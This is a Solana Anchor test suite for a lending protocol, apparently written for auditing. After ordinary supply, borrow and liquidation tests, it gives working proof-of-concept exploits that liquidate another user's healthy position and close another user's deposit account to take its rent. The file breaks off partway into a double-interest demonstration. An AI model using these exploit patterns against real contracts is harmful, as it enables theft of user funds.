import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { MetaLend } from "../target/types/meta_lend";
import { PublicKey, Keypair, SystemProgram } from "@solana/web3.js";
import {
  TOKEN_PROGRAM_ID,
  createMint,
  createAccount,
  mintTo,
  getAccount,
  createTransferInstruction,
} from "@solana/spl-token";
const { expect } = require("chai");

describe("MetaLend Dual-Asset Tests", () => {
  anchor.setProvider(anchor.AnchorProvider.env());
  const program = anchor.workspace.MetaLend as Program<MetaLend>;
  const provider = anchor.getProvider();

  // Test accounts
  let admin: Keypair;
  let user1: Keypair;
  let user2: Keypair;
  let liquidator: Keypair;

  // Token mints and accounts - separate supply and collateral assets
  let usdcMint: PublicKey; // Supply asset (what gets lent/borrowed)
  let ethMint: PublicKey; // Collateral asset (what gets deposited as collateral)

  // User token accounts
  let user1UsdcAccount: PublicKey;
  let user2UsdcAccount: PublicKey;
  let liquidatorUsdcAccount: PublicKey;
  let user1EthAccount: PublicKey;
  let user2EthAccount: PublicKey;
  let liquidatorEthAccount: PublicKey;

  // Program accounts
  let protocolState: PublicKey;
  let market: PublicKey;
  let supplyVault: PublicKey;
  let collateralVault: PublicKey;
  let user1Deposit: PublicKey;
  let user2Deposit: PublicKey;

  // Oracle accounts
  let usdcOracle: PublicKey;
  let ethOracle: PublicKey;

  before(async () => {
    console.log("Setting up dual-asset test environment...");

    // Initialize keypairs
    admin = Keypair.generate();
    user1 = Keypair.generate();
    user2 = Keypair.generate();
    liquidator = Keypair.generate();

    // Airdrop SOL to test accounts
    await provider.connection.confirmTransaction(
      await provider.connection.requestAirdrop(
        admin.publicKey,
        10 * anchor.web3.LAMPORTS_PER_SOL,
      ),
    );
    await provider.connection.confirmTransaction(
      await provider.connection.requestAirdrop(
        user1.publicKey,
        10 * anchor.web3.LAMPORTS_PER_SOL,
      ),
    );
    await provider.connection.confirmTransaction(
      await provider.connection.requestAirdrop(
        user2.publicKey,
        10 * anchor.web3.LAMPORTS_PER_SOL,
      ),
    );
    await provider.connection.confirmTransaction(
      await provider.connection.requestAirdrop(
        liquidator.publicKey,
        10 * anchor.web3.LAMPORTS_PER_SOL,
      ),
    );

    // Create supply mint (USDC - what gets borrowed)
    usdcMint = await createMint(
      provider.connection,
      admin,
      admin.publicKey,
      admin.publicKey,
      6,
    );

    // Create collateral mint (ETH - what gets deposited as collateral)
    ethMint = await createMint(
      provider.connection,
      admin,
      admin.publicKey,
      admin.publicKey,
      9,
    );

    // Create token accounts for supply asset (USDC)
    user1UsdcAccount = await createAccount(
      provider.connection,
      user1,
      usdcMint,
      user1.publicKey,
    );
    user2UsdcAccount = await createAccount(
      provider.connection,
      user2,
      usdcMint,
      user2.publicKey,
    );
    liquidatorUsdcAccount = await createAccount(
      provider.connection,
      liquidator,
      usdcMint,
      liquidator.publicKey,
    );

    // Create token accounts for collateral asset (ETH)
    user1EthAccount = await createAccount(
      provider.connection,
      user1,
      ethMint,
      user1.publicKey,
    );
    user2EthAccount = await createAccount(
      provider.connection,
      user2,
      ethMint,
      user2.publicKey,
    );
    liquidatorEthAccount = await createAccount(
      provider.connection,
      liquidator,
      ethMint,
      liquidator.publicKey,
    );

    // Mint tokens to accounts
    // Supply asset (USDC)
    await mintTo(
      provider.connection,
      admin,
      usdcMint,
      user1UsdcAccount,
      admin,
      1000 * 1e6,
    );
    await mintTo(
      provider.connection,
      admin,
      usdcMint,
      user2UsdcAccount,
      admin,
      500 * 1e6,
    );
    await mintTo(
      provider.connection,
      admin,
      usdcMint,
      liquidatorUsdcAccount,
      admin,
      100 * 1e6,
    );

    // Collateral asset (ETH)
    await mintTo(
      provider.connection,
      admin,
      ethMint,
      user1EthAccount,
      admin,
      10 * 1e9,
    ); // 10 ETH
    await mintTo(
      provider.connection,
      admin,
      ethMint,
      user2EthAccount,
      admin,
      5 * 1e9,
    ); // 5 ETH
    await mintTo(
      provider.connection,
      admin,
      ethMint,
      liquidatorEthAccount,
      admin,
      2 * 1e9,
    ); // 2 ETH

    // Derive PDAs for dual-asset market
    [protocolState] = PublicKey.findProgramAddressSync(
      [Buffer.from("protocol")],
      program.programId,
    );

    [market] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("market"),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
        ethMint.toBuffer(),
      ],
      program.programId,
    );

    [supplyVault] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("supply_vault"),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
      ],
      program.programId,
    );

    [collateralVault] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("collateral_vault"),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        ethMint.toBuffer(),
      ],
      program.programId,
    );

    [user1Deposit] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("user_deposit"),
        user1.publicKey.toBuffer(),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
        ethMint.toBuffer(),
      ],
      program.programId,
    );

    [user2Deposit] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("user_deposit"),
        user2.publicKey.toBuffer(),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
        ethMint.toBuffer(),
      ],
      program.programId,
    );

    // Derive Oracle PDAs
    [usdcOracle] = PublicKey.findProgramAddressSync(
      [Buffer.from("oracle"), usdcMint.toBuffer()],
      program.programId,
    );

    [ethOracle] = PublicKey.findProgramAddressSync(
      [Buffer.from("oracle"), ethMint.toBuffer()],
      program.programId,
    );

    console.log("Dual-asset test environment setup complete!");
    console.log("Supply asset (USDC):", usdcMint.toString());
    console.log("Collateral asset (ETH):", ethMint.toString());
  });

  it("Initialize protocol", async () => {
    console.log("Testing protocol initialization...");

    await program.methods
      .initializeProtocol()
      .accounts({
        protocolState,
        admin: admin.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const protocolStateAccount =
      await program.account.protocolState.fetch(protocolState);
    expect(protocolStateAccount.admin.toString()).to.equal(
      admin.publicKey.toString(),
    );
    expect(protocolStateAccount.totalMarkets.toNumber()).to.equal(0);
    expect(protocolStateAccount.isPaused).to.equal(false);
    console.log("✓ Protocol initialized successfully");
  });

  it("Create oracles for both assets", async () => {
    console.log("Testing oracle creation for both assets...");

    const sourceData = Buffer.from("mock_pyth_source_data");

    // Create USDC Oracle (supply asset) - $1 with 6 decimals
    const usdcPrice = new anchor.BN(1_000_000); // $1.00
    await program.methods
      .createOracle(sourceData, usdcPrice, 6)
      .accounts({
        oracle: usdcOracle,
        mint: usdcMint,
        authority: admin.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    // Create ETH Oracle (collateral asset)
    const ethPrice = new anchor.BN(3000_000_000); // $3000.00 with 6 decimals
    await program.methods
      .createOracle(sourceData, ethPrice, 6)
      .accounts({
        oracle: ethOracle,
        mint: ethMint,
        authority: admin.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const usdcOracleAccount = await program.account.oracle.fetch(usdcOracle);
    const ethOracleAccount = await program.account.oracle.fetch(ethOracle);

    expect(usdcOracleAccount.mint.toString()).to.equal(usdcMint.toString());
    expect(ethOracleAccount.mint.toString()).to.equal(ethMint.toString());

    console.log("✓ Oracles created successfully");
    console.log("  - USDC: $1.00");
    console.log("  - ETH: $3000.00");
  });

  it("Create dual-asset market", async () => {
    console.log("Testing dual-asset market creation...");

    await program.methods
      .createMarket(
        new anchor.BN(1),
        new anchor.BN(8000), // 80% collateral factor
        new anchor.BN(8500), // 85% liquidation threshold
      )
      .accounts({
        market,
        protocolState,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        supplyOracle: usdcOracle,
        collateralOracle: ethOracle,
        supplyVault,
        collateralVault,
        creator: admin.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const marketAccount = await program.account.market.fetch(market);
    expect(marketAccount.supplyMint.toString()).to.equal(usdcMint.toString());
    expect(marketAccount.collateralMint.toString()).to.equal(
      ethMint.toString(),
    );
    expect(marketAccount.marketAdmin.toString()).to.equal(
      admin.publicKey.toString(),
    );
    expect(marketAccount.collateralFactor.toNumber()).to.equal(8000);
    expect(marketAccount.isActive).to.equal(true);

    console.log("✓ Dual-asset market created successfully");
    console.log("  - Supply asset: USDC");
    console.log("  - Collateral asset: ETH");
  });

  it("Initialize user deposit accounts", async () => {
    console.log("Testing user deposit initialization...");

    await program.methods
      .initializeUserDeposit(new anchor.BN(1))
      .accounts({
        userDeposit: user1Deposit,
        market,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        user: user1.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([user1])
      .rpc();

    const depositAccount =
      await program.account.userDeposit.fetch(user1Deposit);
    expect(depositAccount.user.toString()).to.equal(user1.publicKey.toString());
    expect(depositAccount.supplyDeposited.toNumber()).to.equal(0);
    expect(depositAccount.collateralDeposited.toNumber()).to.equal(0);

    console.log("✓ User deposit account initialized");
  });

  it("Supply USDC to market", async () => {
    console.log("Testing supply functionality...");

    const supplyAmount = 500 * 1e6; // 500 USDC

    await program.methods
      .supply(new anchor.BN(1), new anchor.BN(supplyAmount))
      .accounts({
        market,
        supplyVault,
        userDeposit: user1Deposit,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user1UsdcAccount,
        user: user1.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([user1])
      .rpc();

    const depositAccount =
      await program.account.userDeposit.fetch(user1Deposit);
    expect(depositAccount.supplyDeposited.toNumber()).to.equal(supplyAmount);
    expect(depositAccount.ctokenBalance.toNumber()).to.be.greaterThan(0);

    const marketAccount = await program.account.market.fetch(market);
    expect(marketAccount.totalSupplyDeposits.toNumber()).to.equal(supplyAmount);

    console.log(`✓ Supplied ${supplyAmount / 1e6} USDC successfully`);
  });

  it("Borrow USDC against ETH collateral", async () => {
    console.log("Testing borrow functionality with collateral deposit...");

    const collateralAmount = Math.floor(0.1 * 1e9); // 0.1 ETH as collateral
    const borrowAmount = 200 * 1e6; // Borrow 200 USDC (with 0.1 ETH at $3000 = $300, 80% CF = $240 max)

    // Debug the exact values being passed
    console.log("🔍 DEBUG: Exact values being passed to borrow instruction:");
    console.log("Collateral amount (0.1 ETH):", collateralAmount);
    console.log("Borrow amount (200 USDC):", borrowAmount);

    // Manually calculate to identify overflow point
    const ethPrice = 3000_000_000; // $3000 with 6 decimals
    const usdcPrice = 1_000_000; // $1 with 6 decimals
    console.log("ETH price:", ethPrice);
    console.log("USDC price:", usdcPrice);

    // Calculate collateral value: collateralAmount * ethPrice
    console.log(
      "Manual calculation 1: collateral_value = collateralAmount * ethPrice",
    );
    console.log(
      `${collateralAmount} * ${ethPrice} = ${BigInt(collateralAmount) * BigInt(ethPrice)}`,
    );
    console.log("Max u64:", "18446744073709551615");

    // Calculate max borrow value: collateral_value * 8000 / 10000
    const collateralValue = BigInt(collateralAmount) * BigInt(ethPrice);
    console.log(
      "Manual calculation 2: max_borrow_value = collateral_value * 8000 / 10000",
    );
    console.log(
      `${collateralValue} * 8000 / 10000 = ${(collateralValue * BigInt(8000)) / BigInt(10000)}`,
    );

    // Calculate new borrow value: borrowAmount * usdcPrice
    console.log(
      "Manual calculation 3: new_borrow_value = borrowAmount * usdcPrice",
    );
    console.log(
      `${borrowAmount} * ${usdcPrice} = ${BigInt(borrowAmount) * BigInt(usdcPrice)}`,
    );

    console.log(
      "💥 Now attempting borrow instruction that will likely overflow...",
    );

    const user1UsdcBefore = await getAccount(
      provider.connection,
      user1UsdcAccount,
    );
    const user1EthBefore = await getAccount(
      provider.connection,
      user1EthAccount,
    );

    await program.methods
      .borrow(
        new anchor.BN(1),
        new anchor.BN(collateralAmount),
        new anchor.BN(borrowAmount),
      )
      .accounts({
        market,
        supplyVault,
        collateralVault,
        userDeposit: user1Deposit,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user1UsdcAccount,
        userCollateralAccount: user1EthAccount,
        user: user1.publicKey,
        collateralOracle: ethOracle, // Use ETH oracle for collateral
        borrowOracle: usdcOracle, // Use USDC oracle for borrow
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([user1])
      .rpc();

    const depositAccount =
      await program.account.userDeposit.fetch(user1Deposit);
    expect(depositAccount.borrowedAmount.toNumber()).to.equal(borrowAmount);
    expect(depositAccount.collateralDeposited.toNumber()).to.equal(
      collateralAmount,
    );

    const user1UsdcAfter = await getAccount(
      provider.connection,
      user1UsdcAccount,
    );
    const user1EthAfter = await getAccount(
      provider.connection,
      user1EthAccount,
    );

    expect(
      Number(user1UsdcAfter.amount) - Number(user1UsdcBefore.amount),
    ).to.equal(borrowAmount);
    expect(
      Number(user1EthBefore.amount) - Number(user1EthAfter.amount),
    ).to.equal(collateralAmount);

    console.log(`✓ Deposited ${collateralAmount / 1e9} ETH collateral`);
    console.log(`✓ Borrowed ${borrowAmount / 1e6} USDC successfully`);
  });

  it("Setup liquidation scenario", async () => {
    console.log("Setting up liquidation scenario...");
    console.log(
      "NOTE: This test demonstrates oracle price manipulation for educational purposes only!",
    );

    // Initialize second user deposit
    await program.methods
      .initializeUserDeposit(new anchor.BN(1))
      .accounts({
        userDeposit: user2Deposit,
        market,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        user: user2.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([user2])
      .rpc();

    // User2 supplies USDC first
    const supplyAmount = 300 * 1e6;
    await program.methods
      .supply(new anchor.BN(1), new anchor.BN(supplyAmount))
      .accounts({
        market,
        supplyVault,
        userDeposit: user2Deposit,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user2UsdcAccount,
        user: user2.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([user2])
      .rpc();

    // User2 borrows at the edge of liquidation
    // With 0.1 ETH collateral ($300) and 85% liquidation threshold: $300 * 0.85 = $255
    // With 80% collateral factor: $300 * 0.80 = $240 max borrow
    const collateralAmount = Math.floor(0.1 * 1e9); // 0.1 ETH
    const borrowAmount = 200 * 1e6; // Borrow near max allowed

    await program.methods
      .borrow(
        new anchor.BN(1),
        new anchor.BN(collateralAmount),
        new anchor.BN(borrowAmount),
      )
      .accounts({
        market,
        supplyVault,
        collateralVault,
        userDeposit: user2Deposit,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user2UsdcAccount,
        userCollateralAccount: user2EthAccount,
        user: user2.publicKey,
        collateralOracle: ethOracle, // Use ETH oracle for collateral
        borrowOracle: usdcOracle, // Use USDC oracle for borrow
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([user2])
      .rpc();

    console.log("Current position:");
    console.log("- Collateral: 0.1 ETH ($300)");
    console.log("- Debt: $200 USDC");
    console.log("- Liquidation threshold: $300 * 85% = $255");
    console.log("- Position is healthy: $200 < $255 ✓");

    // Manipulate ETH price to trigger liquidation
    console.log(
      "\n🔧 Using TEST-ONLY oracle manipulation to trigger liquidation",
    );
    const lowerEthPrice = new anchor.BN(1800_000_000); // $1800 (down from $3000)
    await program.methods
      .updateOraclePrice(lowerEthPrice)
      .accounts({
        oracle: ethOracle,
        authority: admin.publicKey,
      })
      .signers([admin])
      .rpc();

    console.log("Updated ETH price to $1800");
    console.log("New scenario:");
    console.log("- Collateral: 0.1 ETH ($180)");
    console.log("- Debt: $200 USDC");
    console.log("- Liquidation threshold: $180 * 85% = $153");
    console.log("- Position is NOW LIQUIDATABLE: $200 > $153 💥");

    console.log("✓ Liquidation scenario setup complete");
  });

  it("Liquidate undercollateralized position", async () => {
    console.log("Testing liquidation functionality...");

    const borrowerDeposit =
      await program.account.userDeposit.fetch(user2Deposit);
    console.log(
      `Borrower position: ${borrowerDeposit.borrowedAmount.toNumber() / 1e6} USDC debt, ${borrowerDeposit.collateralDeposited.toNumber() / 1e9} ETH collateral`,
    );

    const liquidationAmount = 50 * 1e6; // Liquidate 50 USDC worth of debt
    const borrowerDepositBefore =
      await program.account.userDeposit.fetch(user2Deposit);

    await program.methods
      .liquidate(new anchor.BN(1), new anchor.BN(liquidationAmount))
      .accounts({
        market,
        supplyVault,
        collateralVault,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        borrowerDeposit: user2Deposit,
        liquidatorSupplyAccount: liquidatorUsdcAccount,
        liquidatorCollateralAccount: liquidatorEthAccount,
        liquidator: liquidator.publicKey,
        oracle: ethOracle,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([liquidator])
      .rpc();

    const borrowerDepositAfter =
      await program.account.userDeposit.fetch(user2Deposit);
    expect(borrowerDepositAfter.borrowedAmount.toNumber()).to.be.lessThan(
      borrowerDepositBefore.borrowedAmount.toNumber(),
    );
    expect(borrowerDepositAfter.collateralDeposited.toNumber()).to.be.lessThan(
      borrowerDepositBefore.collateralDeposited.toNumber(),
    );

    console.log(`✅ Liquidated ${liquidationAmount / 1e6} USDC worth of debt`);
    console.log("✅ Liquidator received ETH collateral with bonus");
  });

  // =============================================================================
  // SECURITY EXPLOITS - DO NOT USE IN PRODUCTION
  // =============================================================================

  describe("EXPLOIT TESTS", () => {
    let attacker: Keypair;
    let attackerUsdcAccount: PublicKey;
    let attackerEthAccount: PublicKey;
    let attackerDeposit: PublicKey;
    let victim: Keypair;
    let victimUsdcAccount: PublicKey;
    let victimEthAccount: PublicKey;
    let victimDeposit: PublicKey;

    before(async () => {
      console.log("\n========================================");
      console.log("SETTING UP EXPLOIT TEST ENVIRONMENT");
      console.log("========================================\n");

      // Initialize attacker
      attacker = Keypair.generate();
      victim = Keypair.generate();

      // Airdrop SOL
      await provider.connection.confirmTransaction(
        await provider.connection.requestAirdrop(
          attacker.publicKey,
          10 * anchor.web3.LAMPORTS_PER_SOL,
        ),
      );
      await provider.connection.confirmTransaction(
        await provider.connection.requestAirdrop(
          victim.publicKey,
          10 * anchor.web3.LAMPORTS_PER_SOL,
        ),
      );

      // Create token accounts
      attackerUsdcAccount = await createAccount(
        provider.connection,
        attacker,
        usdcMint,
        attacker.publicKey,
      );
      attackerEthAccount = await createAccount(
        provider.connection,
        attacker,
        ethMint,
        attacker.publicKey,
      );
      victimUsdcAccount = await createAccount(
        provider.connection,
        victim,
        usdcMint,
        victim.publicKey,
      );
      victimEthAccount = await createAccount(
        provider.connection,
        victim,
        ethMint,
        victim.publicKey,
      );

      // Mint tokens
      await mintTo(
        provider.connection,
        admin,
        usdcMint,
        attackerUsdcAccount,
        admin,
        1000 * 1e6,
      );
      await mintTo(
        provider.connection,
        admin,
        ethMint,
        attackerEthAccount,
        admin,
        10 * 1e9,
      );
      await mintTo(
        provider.connection,
        admin,
        usdcMint,
        victimUsdcAccount,
        admin,
        1000 * 1e6,
      );
      await mintTo(
        provider.connection,
        admin,
        ethMint,
        victimEthAccount,
        admin,
        10 * 1e9,
      );

      // Derive PDAs
      [attackerDeposit] = PublicKey.findProgramAddressSync(
        [
          Buffer.from("user_deposit"),
          attacker.publicKey.toBuffer(),
          new anchor.BN(1).toArrayLike(Buffer, "le", 8),
          usdcMint.toBuffer(),
          ethMint.toBuffer(),
        ],
        program.programId,
      );

      [victimDeposit] = PublicKey.findProgramAddressSync(
        [
          Buffer.from("user_deposit"),
          victim.publicKey.toBuffer(),
          new anchor.BN(1).toArrayLike(Buffer, "le", 8),
          usdcMint.toBuffer(),
          ethMint.toBuffer(),
        ],
        program.programId,
      );

      console.log("✓ Exploit environment ready\n");
    });

    it("EXPLOIT #1: Unauthorized Liquidation - Liquidate ANY User's Position", async () => {
      console.log("\n========================================");
      console.log("EXPLOIT #1: UNAUTHORIZED LIQUIDATION");
      console.log("========================================");
      console.log(
        "\nVULNERABILITY: The liquidate function doesn't verify that",
      );
      console.log(
        "the borrower_deposit account matches the borrower being liquidated.",
      );
      console.log(
        "\nIMPACT: Attacker can liquidate healthy positions or steal collateral\n",
      );

      // Step 1: Setup - Victim creates healthy borrowing position
      console.log("Step 1: Victim sets up a HEALTHY borrowing position...");
      await program.methods
        .initializeUserDeposit(new anchor.BN(1))
        .accounts({
          userDeposit: victimDeposit,
          market,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          user: victim.publicKey,
          systemProgram: SystemProgram.programId,
        })
        .signers([victim])
        .rpc();

      // Victim supplies liquidity
      await program.methods
        .supply(new anchor.BN(1), new anchor.BN(500 * 1e6))
        .accounts({
          market,
          supplyVault,
          userDeposit: victimDeposit,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          userSupplyAccount: victimUsdcAccount,
          user: victim.publicKey,
          tokenProgram: TOKEN_PROGRAM_ID,
        })
        .signers([victim])
        .rpc();

      // Victim borrows against ETH collateral (healthy position)
      const collateralAmount = Math.floor(1 * 1e9); // 1 ETH = $3000 (at current oracle price)
      const borrowAmount = 1000 * 1e6; // Borrow $1000 USDC (well below 80% LTV)

      await program.methods
        .borrow(
          new anchor.BN(1),
          new anchor.BN(collateralAmount),
          new anchor.BN(borrowAmount),
        )
        .accounts({
          market,
          supplyVault,
          collateralVault,
          userDeposit: victimDeposit,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          userSupplyAccount: victimUsdcAccount,
          userCollateralAccount: victimEthAccount,
          user: victim.publicKey,
          collateralOracle: ethOracle,
          borrowOracle: usdcOracle,
          tokenProgram: TOKEN_PROGRAM_ID,
        })
        .signers([victim])
        .rpc();

      const victimPositionBefore =
        await program.account.userDeposit.fetch(victimDeposit);
      console.log(
        `  Victim collateral: ${victimPositionBefore.collateralDeposited.toNumber() / 1e9} ETH ($${(victimPositionBefore.collateralDeposited.toNumber() / 1e9) * 3000})`,
      );
      console.log(
        `  Victim debt: ${victimPositionBefore.borrowedAmount.toNumber() / 1e6} USDC`,
      );
      console.log(
        `  Health Factor: ${(((victimPositionBefore.collateralDeposited.toNumber() / 1e9) * 3000) / (victimPositionBefore.borrowedAmount.toNumber() / 1e6)).toFixed(2)} (>1.0 = HEALTHY)`,
      );
      console.log(
        "  ✓ Victim's position is HEALTHY and should NOT be liquidatable\n",
      );

      // Step 2: Attacker sets up a LIQUIDATABLE position
      console.log(
        "Step 2: Attacker creates their own LIQUIDATABLE position...",
      );
      await program.methods
        .initializeUserDeposit(new anchor.BN(1))
        .accounts({
          userDeposit: attackerDeposit,
          market,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          user: attacker.publicKey,
          systemProgram: SystemProgram.programId,
        })
        .signers([attacker])
        .rpc();

      // Attacker borrows at maximum leverage to make position liquidatable
      const attackerCollateral = Math.floor(0.1 * 1e9); // 0.1 ETH = $300
      const attackerBorrow = 200 * 1e6; // Borrow $200 (close to liquidation threshold)

      await program.methods
        .borrow(
          new anchor.BN(1),
          new anchor.BN(attackerCollateral),
          new anchor.BN(attackerBorrow),
        )
        .accounts({
          market,
          supplyVault,
          collateralVault,
          userDeposit: attackerDeposit,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          userSupplyAccount: attackerUsdcAccount,
          userCollateralAccount: attackerEthAccount,
          user: attacker.publicKey,
          collateralOracle: ethOracle,
          borrowOracle: usdcOracle,
          tokenProgram: TOKEN_PROGRAM_ID,
        })
        .signers([attacker])
        .rpc();

      // Manipulate price to make attacker's position liquidatable
      const lowEthPrice = new anchor.BN(1800_000_000); // Drop ETH to $1800
      await program.methods
        .updateOraclePrice(lowEthPrice)
        .accounts({
          oracle: ethOracle,
          authority: admin.publicKey,
        })
        .signers([admin])
        .rpc();

      const attackerPositionBefore =
        await program.account.userDeposit.fetch(attackerDeposit);
      console.log(
        `  Attacker collateral: ${attackerPositionBefore.collateralDeposited.toNumber() / 1e9} ETH ($${(attackerPositionBefore.collateralDeposited.toNumber() / 1e9) * 1800})`,
      );
      console.log(
        `  Attacker debt: ${attackerPositionBefore.borrowedAmount.toNumber() / 1e6} USDC`,
      );
      console.log(
        `  Health Factor: ${(((attackerPositionBefore.collateralDeposited.toNumber() / 1e9) * 1800) / (attackerPositionBefore.borrowedAmount.toNumber() / 1e6)).toFixed(2)} (<1.0 = LIQUIDATABLE)`,
      );
      console.log("  ✓ Attacker's position is now LIQUIDATABLE\n");

      // Step 3: EXPLOIT - Pass VICTIM's deposit account but liquidate against ATTACKER's position check
      console.log(
        "Step 3: EXPLOIT - Liquidate victim's HEALTHY position using attacker's liquidatable state...",
      );
      console.log("  🚨 Passing victim's deposit account (healthy)");
      console.log(
        "  🚨 Oracle check will pass because attacker's position is liquidatable",
      );
      console.log("  🚨 Funds will be stolen from victim's account!\n");

      const victimCollateralBefore =
        victimPositionBefore.collateralDeposited.toNumber();
      const liquidateAmount = 100 * 1e6; // Try to liquidate 100 USDC

      try {
        // This should work because liquidate() doesn't check if borrower_deposit matches the signer
        await program.methods
          .liquidate(new anchor.BN(1), new anchor.BN(liquidateAmount))
          .accounts({
            market,
            supplyVault,
            collateralVault,
            supplyMint: usdcMint,
            collateralMint: ethMint,
            borrowerDeposit: victimDeposit, // ← VICTIM's account!
            liquidatorSupplyAccount: attackerUsdcAccount, // Attacker receives the funds
            liquidatorCollateralAccount: attackerEthAccount,
            liquidator: attacker.publicKey,
            oracle: ethOracle,
            tokenProgram: TOKEN_PROGRAM_ID,
          })
          .signers([attacker])
          .rpc();

        const victimPositionAfter =
          await program.account.userDeposit.fetch(victimDeposit);
        const victimCollateralAfter =
          victimPositionAfter.collateralDeposited.toNumber();
        const stolenCollateral =
          (victimCollateralBefore - victimCollateralAfter) / 1e9;

        console.log("💥 EXPLOIT SUCCESSFUL!");
        console.log(`  ✓ Victim's HEALTHY position was liquidated`);
        console.log(`  ✓ Stolen collateral: ${stolenCollateral} ETH`);
        console.log(
          `  ✓ Victim debt reduced: ${victimPositionBefore.borrowedAmount.toNumber() / 1e6} → ${victimPositionAfter.borrowedAmount.toNumber() / 1e6} USDC`,
        );
        console.log(
          `\nIMPACT: Attacker can steal collateral from ANY user regardless of health factor!`,
        );

        // Reset oracle price
        await program.methods
          .updateOraclePrice(new anchor.BN(3000_000_000))
          .accounts({
            oracle: ethOracle,
            authority: admin.publicKey,
          })
          .signers([admin])
          .rpc();
      } catch (error) {
        console.log("❌ Exploit failed (may be patched):", error.message);
        throw error;
      }
    });

    it("EXPLOIT #2: Unauthorized Account Closure - Close ANY User's Deposit Account", async () => {
      console.log("\n========================================");
      console.log("EXPLOIT #2: UNAUTHORIZED ACCOUNT CLOSURE");
      console.log("========================================");
      console.log(
        "\nVULNERABILITY: The close_user_deposit function has 'close = user' constraint",
      );
      console.log("but doesn't verify that user_deposit.user == user.key()");
      console.log(
        "\nIMPACT: Anyone can close another user's deposit account and steal rent\n",
      );

      // Step 1: Create a victim account with no balances
      const emptyVictim = Keypair.generate();
      await provider.connection.confirmTransaction(
        await provider.connection.requestAirdrop(
          emptyVictim.publicKey,
          5 * anchor.web3.LAMPORTS_PER_SOL,
        ),
      );

      const [emptyVictimDeposit] = PublicKey.findProgramAddressSync(
        [
          Buffer.from("user_deposit"),
          emptyVictim.publicKey.toBuffer(),
          new anchor.BN(1).toArrayLike(Buffer, "le", 8),
          usdcMint.toBuffer(),
          ethMint.toBuffer(),
        ],
        program.programId,
      );

      console.log("Step 1: Victim creates empty deposit account...");
      await program.methods
        .initializeUserDeposit(new anchor.BN(1))
        .accounts({
          userDeposit: emptyVictimDeposit,
          market,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          user: emptyVictim.publicKey,
          systemProgram: SystemProgram.programId,
        })
        .signers([emptyVictim])
        .rpc();

      const victimDepositInfo =
        await provider.connection.getAccountInfo(emptyVictimDeposit);
      const rentLamports = victimDepositInfo.lamports;
      console.log(
        `  ✓ Victim deposit account created with ${rentLamports} lamports rent\n`,
      );

      // Step 2: Attacker attempts to close victim's account
      console.log(
        "Step 2: EXPLOIT - Attacker closes victim's account without authorization...",
      );
      const attackerBalanceBefore = await provider.connection.getBalance(
        attacker.publicKey,
      );

      try {
        // The vulnerability: We pass victim's deposit account but attacker as user
        // The 'close = user' constraint will send rent to attacker
        await program.methods
          .closeUserDeposit()
          .accounts({
            userDeposit: emptyVictimDeposit, // ← VICTIM's account
            user: attacker.publicKey, // ← ATTACKER as closer
          })
          .signers([attacker])
          .rpc();

        const attackerBalanceAfter = await provider.connection.getBalance(
          attacker.publicKey,
        );
        const stolenLamports = attackerBalanceAfter - attackerBalanceBefore;

        console.log("💥 EXPLOIT SUCCESSFUL!");
        console.log(`  ✓ Attacker closed victim's account without permission`);
        console.log(
          `  ✓ Stolen rent: ${stolenLamports} lamports (≈${(stolenLamports / anchor.web3.LAMPORTS_PER_SOL).toFixed(4)} SOL)`,
        );
        console.log(
          `\nIMPACT: Attacker can close any empty deposit account and steal rent!`,
        );
      } catch (error) {
        console.log("❌ Exploit failed (may be patched):", error.message);
        throw error;
      }
    });

    it("EXPLOIT #3: Double Interest Charge - Users Pay Double Interest on Borrows", async () => {
      console.log("\n========================================");
      console.log("EXPLOIT #3: DOUBLE INTEREST CHARGE");
      console.log("========================================");
      console.log(
        "\nVULNERABILITY: The borrow function applies interest TWICE:",
      );
      console.log("1. First at line 72-87 (before collateralization check)");
      console.log(
        "2. Second at line 117-121 (before updating borrowed_amount)",
      );
      console.log(
        "\nIMPACT: Users pay 2x interest on every borrow transaction\n",
      );

      // Create fresh test user
      const testUser = Keypair.generate();
      await provider.connection.confirmTransaction(
        await provider.connection.requestAirdrop(
          testUser.publicKey,
          5 * anchor.web3.LAMPORTS_PER_SOL,
        ),
      );

      const testUserUsdcAccount = await createAccount(
        provider.connection,
        testUser,
        usdcMint,
        testUser.publicKey,
      );
